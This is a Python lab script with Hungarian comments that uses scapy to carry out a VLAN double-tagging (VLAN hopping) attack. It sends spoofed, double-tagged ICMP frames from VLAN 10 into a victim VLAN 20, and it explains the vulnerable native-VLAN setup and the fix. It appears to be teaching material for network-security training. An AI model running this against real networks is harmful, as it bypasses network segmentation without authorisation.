#!/usr/bin/env python3
r"""Külső tag = a trunk natív VLAN-ja (a trunkon lecsúszik), belső tag = cél-VLAN.
A második switch a BELSŐ taget értelmezi → a keret bejut a másik VLAN-ba.
Egyirányú támadás: a válasz nem tud visszajutni.

A külső címke alapértelmezése 10, mert a támadó az S1 Fa0/3-on (access VLAN 10)
van, és az S1↔S2 trunk (Fa0/24) natív VLAN-ja szintén 10 a sebezhető baseline-ban.
A klasszikus double-tagginghez ezeknek meg kell egyezniük; a 9. fázis védelme
a natív VLAN-t 999-re változtatja, ami elrontja a támadást.

Futtatás (Linux/macOS): sudo python attacker/vlan_double_tag.py eth0 172.16.20.10 [outer] [inner]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\vlan_double_tag.py "Ethernet" 172.16.20.10 [outer] [inner]
"""
import sys
from scapy.all import Ether, Dot1Q, IP, ICMP, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    target = sys.argv[2] if len(sys.argv) > 2 else "172.16.20.10"
    outer = int(sys.argv[3]) if len(sys.argv) > 3 else 10    # trunk natív VLAN-ja = a támadó access VLAN-ja
    inner = int(sys.argv[4]) if len(sys.argv) > 4 else 20    # áldozat VLAN-ja
    conf.iface = iface
    att_mac = mac_of(iface)
    frame = (Ether(dst="aa:aa:aa:aa:aa:aa", src=att_mac) /
             Dot1Q(vlan=outer) / Dot1Q(vlan=inner) /
             IP(src="172.16.10.66", dst=target) / ICMP(type=8, id=0x1234))
    print(f"[*] Double-tagged keretek: outer={outer}, inner={inner}, dst={target}")
    print("[*] Figyeld a PC-W-t (VLAN 20): Linux/macOS: tcpdump -i <iface> icmp; "
          "Windows: Wireshark szűrő 'icmp'.")
    for _ in range(10):
        sendp(frame, verbose=0, iface=iface)
    print("[!] Kész. Az S2-n a 'show interfaces trunk' megmutatja a natív VLAN-t.")

if __name__ == "__main__":
    main()
